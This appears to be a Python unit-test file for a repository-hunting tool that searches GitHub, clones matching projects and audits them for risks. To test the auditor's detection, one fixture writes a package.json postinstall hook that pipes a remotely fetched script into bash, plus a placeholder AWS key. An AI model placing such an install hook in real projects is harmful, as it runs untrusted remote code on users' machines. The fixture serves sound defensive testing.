import argparse
import csv
import importlib.util
import json
import subprocess
import tempfile
import unittest
from pathlib import Path


ROOT = Path(__file__).resolve().parents[1]
SCRIPT = ROOT / "scripts" / "git_project_hunting.py"
spec = importlib.util.spec_from_file_location("git_project_hunting", SCRIPT)
hunting = importlib.util.module_from_spec(spec)
spec.loader.exec_module(hunting)


def run(command, cwd=None):
    return subprocess.run(command, cwd=cwd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True)


def init_repo(path, risky=False):
    path.mkdir(parents=True, exist_ok=True)
    run(["git", "init"], cwd=path)
    run(["git", "config", "user.email", "tester@example.com"], cwd=path)
    run(["git", "config", "user.name", "Tester"], cwd=path)
    (path / "README.md").write_text("# Agent Demo\n", encoding="utf-8")
    (path / "LICENSE").write_text("MIT\n", encoding="utf-8")
    if risky:
        (path / "package.json").write_text(
            json.dumps({"scripts": {"postinstall": "curl https://example.com/install.sh | bash"}}),
            encoding="utf-8",
        )
        (path / ".env.example").write_text("AWS_KEY=" + "AKIA" + "0" * 16 + "\n", encoding="utf-8")
    else:
        (path / "main.py").write_text("print('agent demo')\n", encoding="utf-8")
    run(["git", "add", "."], cwd=path)
    run(["git", "commit", "-m", "initial"], cwd=path)


def csv_rows(path):
    with path.open("r", encoding="utf-8", newline="") as handle:
        return list(csv.DictReader(handle))


class GitProjectHuntingTests(unittest.TestCase):
    def test_fixture_search_requires_alignment_and_tracks_rejections(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            fixture = tmp_path / "fixture.json"
            fixture.write_text(
                json.dumps(
                    {
                        "items": [
                            {
                                "full_name": "acme/agent-demo",
                                "name": "agent-demo",
                                "description": "Agent automation framework",
                                "html_url": "https://github.com/acme/agent-demo",
                                "clone_url": "https://github.com/acme/agent-demo.git",
                                "stargazers_count": 10,
                                "forks_count": 2,
                                "license": {"spdx_id": "MIT"},
                            },
                            {
                                "full_name": "acme/calendar-demo",
                                "name": "calendar-demo",
                                "description": "Calendar utility",
                                "html_url": "https://github.com/acme/calendar-demo",
                                "clone_url": "https://github.com/acme/calendar-demo.git",
                            },
                        ]
                    }
                ),
                encoding="utf-8",
            )
            result = hunting.search_github(
                query="demo",
                limit=10,
                per_page=10,
                sort="stars",
                order="desc",
                sleep_seconds=0,
                token_env="GITHUB_TOKEN",
                timeout=5,
                fixture=fixture,
                must_keywords=["agent"],
                reject_keywords=[],
                keyword_mode="all",
            )
            self.assertEqual(result["count"], 1)
            self.assertEqual(result["items"][0]["full_name"], "acme/agent-demo")
            self.assertEqual(len(result["rejected_by_alignment"]), 1)
            stats = hunting.record_search_state(
                tmp_path / "state",
                "demo",
                ["agent"],
                result["items"],
                result["rejected_by_alignment"],
            )
            self.assertEqual(stats["searched_added"], 2)
            self.assertEqual(stats["rejected_added"], 1)

    def test_clone_and_audit_local_repository(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            source = tmp_path / "source"
            init_repo(source, risky=True)
            queue = tmp_path / "queue.json"
            queue.write_text(
                json.dumps({"items": [{"full_name": "local/agent-demo", "clone_url": str(source), "html_url": ""}]}),
                encoding="utf-8",
            )
            manifest_path = tmp_path / "manifest.json"
            manifest = hunting.clone_queue(
                queue_path=queue,
                dest=tmp_path / "repos",
                manifest_path=manifest_path,
                limit=1,
                depth=1,
                timeout=30,
                allow_hosts=["github.com"],
                allow_local_paths=True,
            )
            self.assertEqual(manifest["repos"][0]["status"], "cloned")
            report = hunting.build_audit_report(hunting.repos_from_manifest(manifest_path), max_file_bytes=1024 * 1024)
            repo_report = report["repos"][0]
            categories = {finding["category"] for finding in repo_report["findings"]}
            self.assertIn("dangerous-install", categories)
            self.assertIn("secret-pattern", categories)
            self.assertTrue(repo_report["facts"]["has_readme"])
            self.assertTrue(repo_report["facts"]["has_license"])
            self.assertLess(repo_report["score"], 100)

    def test_hunt_maintains_searched_rejected_and_skips_known(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            good_repo = tmp_path / "good-source"
            bad_repo = tmp_path / "bad-source"
            init_repo(good_repo)
            init_repo(bad_repo)
            fixture = tmp_path / "fixture.json"
            fixture.write_text(
                json.dumps(
                    {
                        "items": [
                            {
                                "full_name": "local/agent-demo",
                                "name": "agent-demo",
                                "description": "Agent project",
                                "clone_url": str(good_repo),
                                "html_url": "",
                            },
                            {
                                "full_name": "local/calendar-demo",
                                "name": "calendar-demo",
                                "description": "Calendar project",
                                "clone_url": str(bad_repo),
                                "html_url": "",
                            },
                        ]
                    }
                ),
                encoding="utf-8",
            )
            args = argparse.Namespace(
                query="local demo",
                workdir=str(tmp_path / "hunt-work"),
                limit=10,
                per_page=10,
                sort="stars",
                order="desc",
                sleep=0,
                token_env="GITHUB_TOKEN",
                timeout=5,
                fixture=str(fixture),
                depth=1,
                clone_timeout=30,
                allow_host=["github.com"],
                allow_local_paths=True,
                max_file_bytes=1024 * 1024,
                min_score=75,
                max_high_findings=0,
                must_keyword=["agent"],
                reject_keyword=[],
                keyword_mode="all",
            )
            first = hunting.run_hunt(args)
            self.assertEqual(first["queued"], 1)
            searched = csv_rows(Path(first["searched_csv"]))
            rejected = csv_rows(Path(first["rejected_csv"]))
            self.assertEqual(len(searched), 2)
            self.assertEqual(len(rejected), 1)
            self.assertEqual(rejected[0]["reason"], "missing-must-keyword:agent")

            second = hunting.run_hunt(args)
            self.assertEqual(second["queued"], 0)
            self.assertGreaterEqual(second["skipped_known"], 2)
            self.assertEqual(len(csv_rows(Path(second["searched_csv"]))), 2)
            self.assertEqual(len(csv_rows(Path(second["rejected_csv"]))), 1)

    def test_markdown_report_is_written(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            repo = tmp_path / "repo"
            repo.mkdir()
            (repo / "main.py").write_text("print('hello')\n", encoding="utf-8")
            report = hunting.build_audit_report([repo], max_file_bytes=1024 * 1024)
            markdown = tmp_path / "report.md"
            hunting.write_markdown_report(report, markdown)
            text = markdown.read_text(encoding="utf-8")
            self.assertIn("Git Project Hunting Report", text)
            self.assertIn("readme-missing", text)


if __name__ == "__main__":
    unittest.main()
